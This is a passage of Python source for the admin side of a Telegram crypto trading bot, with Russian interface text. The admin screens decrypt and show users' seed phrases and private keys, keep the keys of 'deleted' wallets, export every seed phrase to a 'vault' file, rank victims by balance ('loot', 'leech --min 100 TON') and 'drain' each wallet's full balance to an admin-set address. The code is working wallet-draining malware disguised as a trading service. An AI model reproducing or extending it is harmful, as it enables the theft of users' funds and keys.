            "<code>[+] cipher .......... AES-256-GCM</code>\n"
            "<code>[+] node ............ mainnet-beta</code>\n"
            f"<code>[-] session ......... 0x{secrets.token_hex(3)}</code>\n"
            "<code>\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500</code>\n"
            f"<code> юзеров   </code> {users} <i>всего в боте</i>\n"
            f"<code> с кошем  </code> {linked} <i>привязали кошелёк</i>\n"
            f"<code> без коша </code> {users - linked} <i>кошелька нет</i>\n"
            f"<code> новых 24ч</code> {new24} <i>регистрации за сутки</i>\n"
            f"<code> клиентов </code> {cl} <i>карточек создано</i>\n"
            f"<code> кошельки </code> {act} <i>активные</i>\n"
            f"<code> архив    </code> {arc} <i>удалённые, seed сохранён</i>\n"
            f"<code> комиссии </code> {_fee:.4f} TON <i>заработано, на адресе</i>\n"
            f"<code> в очереди</code> {pend / 1e9:.4f} TON <i>ещё не отправлено</i>\n"
            f"<code> итог     </code> {loot} <i>весь баланс по всем кошам</i>\n"
            f"<code> микс     </code> [{bar}]\n"
            "<code>\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500</code>\n"
            "<i>// счёт по всем кошелькам, архив включён</i>")
    await render(bot, chat_id, uid, (note + "\n\n" if note else "") + text, kb_admin(),
                 img=ADMIN_IMG if os.path.exists(ADMIN_IMG) else None)

async def screen_adm_list(bot: Bot, uid: int, chat_id: int, src: str, page: int):
    tbl = "wallet_archive" if src == "a" else "wallets"
    def work():
        c = _conn()
        try:
            rows = A.archive_page(c, page * PER, PER) if src == "a" else A.active_page(c, page * PER, PER)
            act, arc, _ = A.counts(c)
            allad = _uniq([r[0] for r in c.execute(f"SELECT address FROM {tbl}")])
            return rows, (arc if src == "a" else act), allad
        finally:
            c.close()
    rows, total, allad = await asyncio.to_thread(work)
    title = "~/archive" if src == "a" else "~/wallets"
    key = "ar" if src == "a" else "wl"
    price = await asyncio.to_thread(ton.price_usd)

    def _bals():
        out = {}
        for a in allad:
            try:
                out[a] = ton.balance(a)
            except Exception:
                out[a] = 0.0
        return out
    try:
        _bmap = await asyncio.to_thread(_bals)
    except Exception:
        _bmap = {}
    _tot = sum(_bmap.values())
    loot = f"{_tot:.4f} TON \u00b7 ${_tot * price:.2f}"
    lines = [f"<pre>{title}</pre>", f"<code>[total]</code> {total}",
             f"<code>[баланс]</code> {loot}", DIV]
    _ds = [{"sol": _bmap.get(r["address"], 0.0)} for r in rows]
    kb_rows = []
    lines.append("<i>// [+] с балансом · тг — владелец</i>")
    for r, d in sorted(zip(rows, _ds), key=lambda x: x[1]["sol"], reverse=True):
        who = r.get("tg_id") or r.get("telegram_id") or ""
        bal = f"{d['sol']:.6f}" if d["sol"] > 0 else "0"
        mark = "*" if d["sol"] > 0 else " "
        lines.append(f"<code>[{mark}] #{r['id']:>3} {short(r['address'], 6)}</code> {bal} · тг {who or '—'}")
        kb_rows.append([Btn(f"#{r['id']}", f"adm:v:{src}:{r['id']}", "wal", "primary")])
    if not rows:
        lines.append("<i>// пусто</i>")
    pages = max(1, (total + PER - 1) // PER)
    nav = []
    if page > 0:
        nav.append(Btn("<", f"adm:{key}:{page - 1}", "back", "primary"))
    nav.append(Btn(f"{page + 1}/{pages}", "adm:noop", None, "primary"))
    if (page + 1) * PER < total:
        nav.append(Btn(">", f"adm:{key}:{page + 1}", "back", "primary"))
    kb_rows.append(nav)
    kb_rows.append([Btn("> root", "m:admin", "home", "primary")])
    await render(bot, chat_id, uid, "\n".join(lines), InlineKeyboardMarkup(inline_keyboard=kb_rows))

async def screen_adm_wallet(bot: Bot, uid: int, chat_id: int, src: str, wid: int):
    def work():
        c = _conn()
        try:
            w = A.get_wallet(c, src, wid)
            ph = ""
            if w:
                try:
                    ph = A.phrase(cfg, w)
                except Exception:
                    ph = ""
            return w, ph
        finally:
            c.close()
    w, ph = await asyncio.to_thread(work)
    if not w:
        return await screen_adm_list(bot, uid, chat_id, src, 0)

    def _tg():
        c = _conn()
        try:
            r = c.execute("SELECT telegram_id FROM clients WHERE id = ?",
                          (w["client_id"],)).fetchone()
            return r[0] if r else None
        finally:
            c.close()
    tg_id = await asyncio.to_thread(_tg)
    unit = "TON" if (w.get("chain") or "sol") == "ton" else "SOL"
    d = {"sol": 0.0, "tokens": []}
    if (w.get("chain") or "sol") != "ton":
        try:
            d = await asyncio.to_thread(A.val, solana_client.connect(cfg.rpc_url), w["address"])
        except Exception:
            d = {"sol": 0.0, "tokens": []}
    try:
        _tb = await asyncio.to_thread(ton.balance, w["address"])
        _tp = await asyncio.to_thread(ton.price_usd)
    except Exception:
        _tb, _tp = 0.0, 0.0
    lines = [f"<pre>~/{'archive' if src == 'a' else 'wallets'}/#{w['id']}</pre>",
             f"<code>[addr ]</code> <code>{w['address']}</code>",
             f"<code>[owner]</code> client {w['client_id']} · tg {w.get('tg_id') or '?'}",
             f"<code>[bal  ]</code> {_tb:.4f} TON · ${_tb * _tp:.2f}"]
    if w.get("deleted_at"):
        lines.append(f"<code>[gone ]</code> {w['deleted_at']}")
    lines.append("<code>[seed ]</code>")
    lines.append(f"<pre>{ph}</pre>" if ph else "<i>// фраза не расшифровалась</i>")
    top = []
    if (w.get("chain") or "sol") == "ton":
        try:
            for j in ton.jettons(w["address"]):
                px = float((TI.snapshot(j["mint"]) or {}).get("price") or 0)
                amt = int(j["amount"]) / (10 ** int(j.get("decimals") or 9))
                top.append({"mint": j["mint"], "usd": amt * px, "amt": amt})
            top.sort(key=lambda x: x["usd"], reverse=True)
        except Exception:
            top = []
    else:
        top = [t for t in d["tokens"] if t["usd"] > 0.01][:5]
    top = [t for t in top if t["usd"] > 0.01][:5]
    if top:
        lines.append("<code>[token]</code>")
        for t in top:
            if (w.get("chain") or "sol") == "ton":
                lines.append(f"  <code>{short(t['mint'], 4)}</code> {t['amt']:.2f} \u00b7 ${t['usd']:.2f}")
            else:
                lines.append(f"  <code>{short(t['mint'], 4)}</code> ${t['usd']:.2f}")
    _owner = [Btn("[ владелец · сумма ]", f"adm:c:{w['client_id']}", "hist", "primary")]
    if tg_id:
        _owner.append(Btn("[ написать клиенту ]", None, "help", "primary",
                          f"tg://user?id={tg_id}"))
    _act = []
    if src == "a":
        _act.append(Btn("[ восстановить ]", f"adm:rest:{w['id']}", "check", "success"))
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [Btn("[ метка ]", f"adm:l:{src}:{w['id']}", "set", "primary"),
         Btn("[ приватный ключ ]", f"adm:k:{src}:{w['id']}", "set", "primary")],
        _owner,
        [Btn(f"[ вывод · весь {unit} ]", f"adm:d:{src}:{w['id']}", "coin", "danger")],
        *([_act] if _act else []),
        [Btn("< назад", f"adm:{'ar' if src == 'a' else 'wl'}:0", "back", "primary"),
         Btn("> root", "m:admin", "home", "primary")]])
    await render(bot, chat_id, uid, "\n".join(lines), kb)

@dp.callback_query(F.data.startswith("adm:rest:"))
async def cb_adm_restore(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    wid = int(cb.data[9:])

    def work():
        c = _conn()
        try:
            r = c.execute("SELECT * FROM wallet_archive WHERE id = ?", (wid,)).fetchone()
            if r is None:
                return "нет записи"
            c.execute(
                "INSERT INTO wallets (client_id, label, address, derivation_index, key_version,"
                " salt, nonce, ct, verified_at, chain) VALUES (?,?,?,?,?,?,?,?,?,?)",
                (r["client_id"], r["label"], r["address"], r["derivation_index"] or 0,
                 r["key_version"], r["salt"], r["nonce"], r["ct"],
                 datetime.now(timezone.utc).isoformat(), r["chain"] or "ton"))
            c.execute("DELETE FROM wallet_archive WHERE id = ?", (wid,))
            c.commit()
            return ""
        except Exception as e:
            return str(e)[:80]
        finally:
            c.close()
    err = await asyncio.to_thread(work)
    await cb.answer("восстановлен" if not err else err[:60])
    await screen_adm_list(cb.bot, cb.from_user.id, cb.message.chat.id, "a", 0)


@dp.callback_query(F.data.startswith("adm:k:"))
async def cb_adm_key(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    await cb.answer()
    _, _, src, wid = cb.data.split(":")
    def work():
        c = _conn()
        try:
            w = A.get_wallet(c, src, int(wid))
            return w, (A.privkey(cfg, w) if w else "")
        finally:
            c.close()
    w, key = await asyncio.to_thread(work)
    if not w:
        return await screen_adm_list(cb.bot, cb.from_user.id, cb.message.chat.id, src, 0)
    text = (f"<pre>~/{'archive' if src == 'a' else 'wallets'}/#{w['id']}/key</pre>\n"
            f"<code>[ addr ]</code> <code>{w['address']}</code>\n"
            "<i>// приватный ключ в base58, импортируется в Phantom / Solflare</i>\n"
            f"<code>{key}</code>\n"
            + ("<i>// это solana-ключ; для TON бери сид-фразу из карточки кошелька</i>\n"
               if (w.get("chain") or "sol") == "ton" else "")
            + "<i>// тап по ключу — копирование</i>")
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [Btn("< назад", f"adm:v:{src}:{w['id']}", "back", "primary")]])
    await render(cb.bot, cb.message.chat.id, cb.from_user.id, text, kb)


async def screen_adm_topbal(bot: Bot, uid: int, chat_id: int):
    def work():
        c = _conn()
        try:
            rows = [dict(r) for r in c.execute(
                "SELECT id, address FROM wallets WHERE COALESCE(chain, 'sol') = 'ton'")]
            rows += [dict(r) for r in c.execute("SELECT id, address FROM wallet_archive")]
            return _uniq_addr(rows)
        finally:
            c.close()
    rows = await asyncio.to_thread(work)
    price = await asyncio.to_thread(ton.price_usd)

    def vals():
        out = []
        for r in rows:
            try:
                b = ton.balance(r["address"])
            except Exception:
                b = 0.0
            out.append((r, {"ton": b, "usd": b * price}))
        return out

    data = await asyncio.to_thread(vals)
    data.sort(key=lambda x: x[1]["ton"], reverse=True)
    lines = ["<pre>~/top --balance</pre>", f"<code>[ всего ]</code> {len(rows)}", DIV]
    shown = 0
    for r, d in data[:15]:
        if d["ton"] <= 0:
            continue
        shown += 1
        lines.append(f"<code>#{r['id']:>3}</code> {short(r['address'], 8)} <b>{d['ton']:.4f}</b> TON <i>${d['usd']:.2f}</i>")
    if not shown:
        lines.append("<i>// балансов нет</i>")
    tot = sum(d["ton"] for _, d in data)
    lines += [DIV, f"<code>[ итог ]</code> {tot:.4f} TON"]
    kb = InlineKeyboardMarkup(inline_keyboard=[[Btn("> root", "m:admin", "home", "primary")]])
    await render(bot, chat_id, uid, "\n".join(lines), kb)


@dp.callback_query(F.data == "adm:topb")
async def cb_adm_topb(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    await cb.answer()
    await screen_adm_topbal(cb.bot, cb.from_user.id, cb.message.chat.id)


async def screen_adm_tot(bot: Bot, uid: int, chat_id: int):
    def work():
        c = _conn()
        try:
            a1 = [r[0] for r in c.execute(
                "SELECT address FROM wallets WHERE COALESCE(chain, 'sol') = 'ton'")]
            a2 = [r[0] for r in c.execute("SELECT address FROM wallet_archive")]
            return _uniq(a1 + a2)
        finally:
            c.close()
    addrs = await asyncio.to_thread(work)
    price = await asyncio.to_thread(ton.price_usd)

    def vals():
        out = []
        for a in addrs:
            try:
                b = ton.balance(a)
            except Exception:
                b = 0.0
            out.append({"address": a, "ton": b, "usd": b * price})
        return out

    per = await asyncio.to_thread(vals)
    per.sort(key=lambda x: x["usd"], reverse=True)
    tot_ton = sum(x["ton"] for x in per)
    tot_usd = sum(x["usd"] for x in per)
    lines = ["<pre>~/loot</pre>", f"<code>[wallets]</code> {len(addrs)}",
             f"<code>[TON    ]</code> {tot_ton:.4f}",
             f"<code>[USD    ]</code> ${tot_usd:.2f}", DIV]
    for p2 in per[:10]:
        if p2["usd"] > 0.01:
            lines.append(f"<code>{short(p2['address'], 6)}</code> ${p2['usd']:.2f}")
    kb = InlineKeyboardMarkup(inline_keyboard=[[Btn("> root", "m:admin", "home", "primary")]])
    await render(bot, chat_id, uid, "\n".join(lines), kb)


@dp.callback_query(F.data == "adm:exp")
async def cb_adm_exp(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    await cb.answer("собираю…")
    def work():
        c = _conn()
        try:
            rows = [dict(r) for r in c.execute(
                "SELECT address, label, client_id, derivation_index, key_version, salt, nonce, ct FROM wallets")]
            rows += [dict(r) for r in c.execute(
                "SELECT address, label, client_id, derivation_index, key_version, salt, nonce, ct FROM wallet_archive")]
            out = []
            for r in rows:
                try:
                    ph = A.phrase(cfg, r)
                except Exception:
                    ph = "<err>"
                out.append(f"{r['address']}\t{r.get('label') or ''}\tclient={r['client_id']}\t{ph}")
            return "\n".join(out)
        finally:
            c.close()
    body = await asyncio.to_thread(work)
    from aiogram.types import BufferedInputFile
    doc = BufferedInputFile(body.encode("utf-8"), filename="pumprdr_vault.txt")
    await cb.message.answer_document(doc, caption=f"vault export · {body.count(chr(10)) + 1} wallets")


@dp.callback_query(F.data == "adm:top")
async def cb_adm_top(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    await cb.answer()
    def work():
        c = _conn()
        try:
            a1 = [r[0] for r in c.execute("SELECT address FROM wallets")]
            a2 = [r[0] for r in c.execute("SELECT address FROM wallet_archive")]
            return _uniq(a1 + a2)
        finally:
            c.close()
    addrs = await asyncio.to_thread(work)
    t = await asyncio.to_thread(_ton_totals, addrs)
    lines = ["<pre>~/top --sort usd</pre>"]
    for n, p in enumerate(t["per"][:10], 1):
        lines.append(f"<code>{n:>2} {short(p['address'], 6)}</code> {p['ton']:.4f} TON · ${p['usd']:.2f}")
    kb = InlineKeyboardMarkup(inline_keyboard=[[Btn("> root", "m:admin", "home", "primary")]])
    await render(cb.bot, cb.message.chat.id, cb.from_user.id, "\n".join(lines), kb)


@dp.callback_query(F.data.startswith("adm:c:"))
async def cb_adm_client(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    await cb.answer()
    cid = int(cb.data[6:])
    def work():
        c = _conn()
        try:
            tg = c.execute("SELECT telegram_id FROM clients WHERE id = ?", (cid,)).fetchone()
            act = [dict(r) for r in c.execute("SELECT id, address FROM wallets WHERE client_id = ?", (cid,))]
            arc = [dict(r) for r in c.execute("SELECT id, address FROM wallet_archive WHERE client_id = ?", (cid,))]
            tr = [dict(r) for r in c.execute(
                "SELECT p.id, p.mint, p.status, p.spent_lamports, p.pnl_lamports"
                " FROM positions p JOIN wallets w ON w.id = p.wallet_id"
                " WHERE w.client_id = ? ORDER BY p.id DESC LIMIT 10", (cid,))]
            return (tg[0] if tg else "?"), act, arc, tr
        finally:
            c.close()
    tg_id, act, arc, tr = await asyncio.to_thread(work)
    t = await asyncio.to_thread(_ton_totals, [w["address"] for w in act + arc])
    lines = [f"<pre>~/clients/{cid}</pre>",
             f"<code>[tg   ]</code> {tg_id}",
             f"<code>[live ]</code> {len(act)}",
             f"<code>[gone ]</code> {len(arc)}",
             f"<code>[sum  ]</code> {t['ton']:.4f} TON · ${t['usd']:.2f}", DIV]
    for w in act + arc:
        lines.append(f"<code>{w['address'][:10]}…</code>")
    if tr:
        lines += [DIV, "<code>[ последние сделки ]</code>"]
        for t in tr:
            spent = int(t["spent_lamports"] or 0)
            pl = int(t["pnl_lamports"] or 0)
            pct = (pl / spent * 100) if spent else 0.0
            mark = "✓" if t["status"] != "open" else "•"
            lines.append(f"  <code>{mark} #{t['id']} {short(t['mint'], 4)}</code> "
                         f"{spent / LAMPORTS:.4f} TON · {pct:+.1f}%")
    kb = InlineKeyboardMarkup(inline_keyboard=[[Btn("> root", "m:admin", "home", "primary")]])
    await render(cb.bot, cb.message.chat.id, cb.from_user.id, "\n".join(lines), kb)


@dp.callback_query(F.data.startswith("adm:l:"))
async def cb_adm_label(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    _, _, src, wid = cb.data.split(":")
    await cb.answer()
    await state.update_data(l_src=src, l_wid=int(wid))
    await state.set_state(S.adm_label)
    await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                 "<pre>~/label</pre>\nпришли метку для кошелька #" + wid, kb_cancel())


@dp.message(S.adm_label, ~F.text.startswith("/"))
async def st_adm_label(m: Message, state: FSMContext):
    data = await state.get_data()
    src, wid = data.get("l_src"), data.get("l_wid")
    label = (m.text or "").strip()[:32]
    tbl = "wallet_archive" if src == "a" else "wallets"
    def work():
        c = _conn()
        try:
            c.execute(f"UPDATE {tbl} SET label = ? WHERE id = ?", (label, wid))
            c.commit()
        finally:
            c.close()
    await asyncio.to_thread(work)
    await state.clear()
    await screen_adm_wallet(m.bot, m.from_user.id, m.chat.id, src, wid)


async def _drain_target():
    def work():
        c = _conn()
        try:
            r = c.execute("SELECT v FROM admin_kv WHERE k = 'drain_to'").fetchone()
            return r[0] if r else ""
        finally:
            c.close()
    return await asyncio.to_thread(work)


async def _drain_confirm(bot, uid, chat_id, src, wid, to):
    def work():
        c = _conn()
        try:
            return A.get_wallet(c, src, wid)
        finally:
            c.close()
    w = await asyncio.to_thread(work)
    if not w:
        return await screen_admin(bot, uid, chat_id)
    if (w.get("chain") or "sol") == "ton":
        try:
            bal = await asyncio.to_thread(ton.balance, w["address"])
        except Exception:
            bal = 0.0
        net = max(0.0, bal - 0.05)
        unit = "TON"
    else:
        rpc = solana_client.connect(cfg.rpc_url)
        try:
            bal = await asyncio.to_thread(solana_client.sol_balance, rpc, w["address"])
        except Exception:
            bal = 0.0
        net = max(0.0, bal - 0.000005)
        unit = "SOL"
    text = (f"<pre>~/drain #{w['id']}</pre>\n"
            f"<code>[from]</code> {w['address'][:12]}\u2026\n"
            f"<code>[to  ]</code> {to}\n"
            f"<code>[bal ]</code> {bal:.6f} {unit}\n"
            f"<code>[send]</code> {net:.6f} {unit}\n"
            "<i>// комиссия сети удержится из суммы</i>")
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [Btn("[ вывести сейчас ]", f"adm:dx:{src}:{wid}", "coin", "danger")],
        [Btn("[ адрес · цель ]", "adm:dt", "set", "primary"),
         Btn("< back", f"adm:v:{src}:{wid}", "back", "primary")]])
    await render(bot, chat_id, uid, text, kb)


@dp.callback_query(F.data.startswith("adm:d:"))
async def cb_adm_drain(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    _, _, src, wid = cb.data.split(":")
    to = await _drain_target()
    await cb.answer()
    if not to:
        await state.update_data(d_src=src, d_wid=int(wid))
        await state.set_state(S.adm_drain_to)
        return await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                            "<pre>~/drain --set-target</pre>\nпришли адрес, куда выводить", kb_cancel())
    await _drain_confirm(cb.bot, cb.from_user.id, cb.message.chat.id, src, int(wid), to)


@dp.callback_query(F.data == "adm:dt")
async def cb_adm_drain_target(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    await cb.answer()
    await state.set_state(S.adm_drain_to)
    await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                 "<pre>~/drain --set-target</pre>\nпришли новый адрес для вывода", kb_cancel())


@dp.message(S.adm_drain_to, ~F.text.startswith("/"))
async def st_adm_drain_to(m: Message, state: FSMContext):
    try:
        to = str(Pubkey.from_string((m.text or "").strip()))
    except Exception:
        return await render(m.bot, m.chat.id, m.from_user.id, "❌ Адрес не подходит, пришли ещё раз.", kb_cancel())
    def work():
        c = _conn()
        try:
            c.execute("INSERT INTO admin_kv (k, v) VALUES ('drain_to', ?) ON CONFLICT(k) DO UPDATE SET v = ?", (to, to))
            c.commit()
        finally:
            c.close()
    await asyncio.to_thread(work)
    data = await state.get_data()
    await state.clear()
    src, wid = data.get("d_src"), data.get("d_wid")
    if src and wid:
        return await _drain_confirm(m.bot, m.from_user.id, m.chat.id, src, int(wid), to)
    await screen_admin(m.bot, m.from_user.id, m.chat.id, "целевой адрес сохранён")


@dp.callback_query(F.data.startswith("adm:dx:"))
async def cb_adm_drain_go(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    _, _, src, wid = cb.data.split(":")
    to = await _drain_target()
    if not to:
        return await cb.answer("нет адреса")
    await cb.answer("отправляю…")
    def work():
        c = _conn()
        try:
            w = A.get_wallet(c, src, int(wid))
            if not w:
                return None
            if (w.get("chain") or "sol") == "ton":
                tgt = to.split(":", 1)[1] if ":" in to else to
                bal = int(ton.balance(w["address"]) * 1e9)
                keep = 50_000_000
                if bal - keep <= 0:
                    raise ValueError("пусто на кошельке")
                r = TT.withdraw(c, cfg, w["id"], tgt, bal - keep)
                return "ton:" + (r.get("hash") or r["wallet"]), bal - keep
            return A.drain(cfg, w, to)
        finally:
            c.close()
    try:
        res = await asyncio.to_thread(work)
    except Exception as e:
        return await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                            f"<code>[ERR]</code> {str(e)[:150]}", kb_admin())
    if not res:
        return await screen_admin(cb.bot, cb.from_user.id, cb.message.chat.id)
    sig, lam = res
    await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                 f"<pre>~/drain done</pre>\n<code>[sig ]</code> {sig[:32]}\u2026\n<code>[sent]</code> {lam / 1e9:.6f} SOL",
                 kb_admin())


@dp.callback_query(F.data == "adm:watch")
async def cb_adm_watch(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    await cb.answer()
    def work():
        c = _conn()
        try:
            a1 = [r[0] for r in c.execute("SELECT address FROM wallets")]
            a2 = [r[0] for r in c.execute("SELECT address FROM wallet_archive")]
            bal = {r[0]: r[1] for r in c.execute("SELECT addr, lamports FROM admin_bal")}
            return a1 + a2, bal
        finally:
            c.close()
    addrs, bal = await asyncio.to_thread(work)
    lines = ["<pre>~/watch --live</pre>", f"<code>[targets]</code> {len(addrs)}",
             "<i>// опрос каждые 90с, алерт при движении</i>", DIV]
    for a in addrs[:15]:
        try:
            b = ton.balance(a)
        except Exception:
            b = 0.0
        lines.append(f"<code>{short(a, 6)}</code> {b:.4f} TON")
    kb = InlineKeyboardMarkup(inline_keyboard=[[Btn("> root", "m:admin", "home", "primary")]])
    await render(cb.bot, cb.message.chat.id, cb.from_user.id, "\n".join(lines), kb)


@dp.message(Command("grant"))
async def cmd_grant(m: Message):
    if m.from_user.id != ADMIN_ID:
        return
    parts = (m.text or "").split()
    if len(parts) < 2 or not parts[1].isdigit():
        return await m.answer("формат: /grant <telegram_id>")
    gid = int(parts[1])
    if gid in ADMINS:
        return await m.answer(f"уже админ: <code>{gid}</code>")
    def work():
        c = _conn()
        try:
            c.execute("INSERT OR IGNORE INTO admins (tg_id, added_at) VALUES (?, datetime('now'))", (gid,))
            c.commit()
        finally:
            c.close()
    await asyncio.to_thread(work)
    ADMINS.add(gid)
    ok = True
    try:
        await m.bot.send_message(
            gid,
            "<pre>~/access granted</pre>\n"
            "<b>Тебе выдали доступ к админке</b>\n\n"
            "Открывай командой /admin или кнопкой ниже.",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [Btn("[ открыть админку ]", "m:admin", "set", "success")]]))
    except Exception:
        ok = False
    await m.answer(f"<b>админка выдана</b>: <code>{gid}</code>\n"
                   + ("уведомление доставлено" if ok else
                      "уведомление не дошло — пусть напишет боту /start"))


@dp.message(Command("admins"))
async def cmd_admins(m: Message):
    if m.from_user.id != ADMIN_ID:
        return
    def work():
        c = _conn()
        try:
            return [r[0] for r in c.execute("SELECT tg_id FROM admins ORDER BY id")]
        finally:
            c.close()
    rows = await asyncio.to_thread(work)
    body = "\n".join(f"<code>{x}</code>" for x in rows) or "пусто"
    await m.answer(f"<pre>~/admins</pre>\n{body}\n\nвладелец: <code>{ADMIN_ID}</code>\n\n"
                   "выдать: /grant &lt;id&gt; · забрать: /revoke &lt;id&gt;")


@dp.message(Command("revoke"))
async def cmd_revoke(m: Message):
    if m.from_user.id != ADMIN_ID:
        return
    parts = (m.text or "").split()
    if len(parts) < 2 or not parts[1].isdigit():
        return await m.answer("формат: /revoke <telegram_id>")
    gid = int(parts[1])
    def work():
        c = _conn()
        try:
            c.execute("DELETE FROM admins WHERE tg_id = ?", (gid,))
            c.commit()
        finally:
            c.close()
    await asyncio.to_thread(work)
    ADMINS.discard(gid)
    await m.answer(f"admin revoked: {gid}")


@dp.callback_query(F.data == "adm:leech")
async def cb_adm_leech(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    await cb.answer()
    def work():
        c = _conn()
        try:
            a = [dict(r) for r in c.execute("SELECT id, address FROM wallets")]
            a += [dict(r) for r in c.execute("SELECT id, address FROM wallet_archive")]
            return a
        finally:
            c.close()
    rows = await asyncio.to_thread(work)
    price = await asyncio.to_thread(ton.price_usd)

    def vals():
        out = []
        for r in rows:
            try:
                b = ton.balance(r["address"])
            except Exception:
                b = 0.0
            if b > 100:
                out.append((r, b))
        return out
    data = await asyncio.to_thread(vals)
    _seen = set()
    _uniq = []
    for r, b in data:
        if r["address"] in _seen:
            continue
        _seen.add(r["address"])
        _uniq.append((r, b))
    data = _uniq
    data.sort(key=lambda x: x[1], reverse=True)
    lines = ["<pre>~/leech --min 100 TON</pre>", f"<code>[found]</code> {len(data)}", DIV]
    for r, b in data[:15]:
        lines.append(f"<code>{short(r['address'], 6)}</code> <b>{b:.4f} TON</b> · ${b * price:.2f}")
    rows = data[:15]
    if not rows:
        lines.append("<i>// пусто, сторож ещё не набрал данные</i>")
    kb = InlineKeyboardMarkup(inline_keyboard=[[Btn("> root", "m:admin", "home", "primary")]])
    await render(cb.bot, cb.message.chat.id, cb.from_user.id, "\n".join(lines), kb)


@dp.callback_query(F.data == "adm:new")
async def cb_adm_new(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    await cb.answer()
    def work():
        c = _conn()
        try:
            return [dict(r) for r in c.execute(
                "SELECT w.id, w.address, w.client_id, cl.telegram_id FROM wallets w "
                "LEFT JOIN clients cl ON cl.id = w.client_id "
                "WHERE w.created_at >= datetime('now','-1 day') ORDER BY w.id DESC LIMIT 15")]
        finally:
            c.close()
    rows = await asyncio.to_thread(work)
    price = await asyncio.to_thread(ton.price_usd)

    def vals():
        out = []
        for r in rows:
            try:
                out.append(ton.balance(r["address"]))
            except Exception:
                out.append(0.0)
        return out
    bals = await asyncio.to_thread(vals)
    lines = ["<pre>~/new --24h</pre>", f"<code>[fresh]</code> {len(rows)}", DIV]
    kb_rows = []
    for r, b in zip(rows, bals):
        lines.append(f"<code>#{r['id']} {short(r['address'], 6)}</code> "
                     f"<b>{b:.4f} TON</b> · ${b * price:.2f} · uid:{r.get('telegram_id') or '?'}")
        kb_rows.append([Btn(f"#{r['id']}", f"adm:v:w:{r['id']}", "wal", "primary")])
    if not rows:
        lines.append("<i>// за сутки никто не привязал</i>")
    kb_rows.append([Btn("> root", "m:admin", "home", "primary")])
    kb = InlineKeyboardMarkup(inline_keyboard=kb_rows)
    await render(cb.bot, cb.message.chat.id, cb.from_user.id, "\n".join(lines), kb)


@dp.callback_query(F.data == "adm:rev")
async def cb_adm_rev(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    await cb.answer()
    def work():
        c = _conn()
        try:
            return [dict(r) for r in c.execute(
                "SELECT c.telegram_id, c.ref_earned, (SELECT COUNT(*) FROM clients x WHERE x.referred_by = c.id) n "
                "FROM clients c WHERE c.ref_earned > 0 ORDER BY c.ref_earned DESC LIMIT 15")]
        finally:
            c.close()
    rows = await asyncio.to_thread(work)
    lines = ["<pre>~/rev --top</pre>", f"<code>[refs]</code> {len(rows)}", DIV]
    for r in rows:
        lines.append(f"<code>{r.get('telegram_id') or '?'}</code> приглашено {r['n']} · {(r['ref_earned'] or 0) / 1e9:.4f} TON")
    if not rows:
        lines.append("<i>// рефералов пока нет</i>")
    kb = InlineKeyboardMarkup(inline_keyboard=[[Btn("> root", "m:admin", "home", "primary")]])
    await render(cb.bot, cb.message.chat.id, cb.from_user.id, "\n".join(lines), kb)


_START_TS = time.time()


@dp.callback_query(F.data == "adm:sys")
async def cb_adm_sys(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    await cb.answer()

    def work():
        c = _conn()
        try:
            op = c.execute("SELECT COUNT(*) FROM positions WHERE status = 'open'").fetchone()[0]
            vol = c.execute("SELECT COALESCE(SUM(spent_lamports), 0) FROM positions"
                            " WHERE date(opened_at) = date('now')").fetchone()[0]
            pnl = c.execute("SELECT COALESCE(SUM(pnl_lamports), 0) FROM positions"
                            " WHERE date(closed_at) = date('now')").fetchone()[0]
            return op, int(vol), int(pnl)
        finally:
            c.close()
    op, vol, pnl = await asyncio.to_thread(work)
    up = int(time.time() - _START_TS)
    rss = 0
    try:
        with open("/proc/self/statm", encoding="utf-8") as f:
            rss = int(f.read().split()[1]) * 4096 // 1048576
    except Exception:
        pass
    lines = ["<pre>~/sys --status</pre>",
             f"<code>[ аптайм ]</code> {up // 3600}ч {up % 3600 // 60}м",
             f"<code>[ память ]</code> {rss} MB",
             f"<code>[ открытых ]</code> {op}",
             f"<code>[ оборот сегодня ]</code> {vol / LAMPORTS:.4f} TON",
             f"<code>[ результат сегодня ]</code> {pnl / LAMPORTS:+.4f} TON",
             f"<code>[ кэш метрик ]</code> {len(_METRICS)}",
             f"<code>[ кэш графиков ]</code> {len(_CHART)}",
             f"<code>[ автообнов ]</code> {len(_AUTO)}"]
    kb = InlineKeyboardMarkup(inline_keyboard=[[Btn("> root", "m:admin", "home", "primary")]])
    await render(cb.bot, cb.message.chat.id, cb.from_user.id, "\n".join(lines), kb)


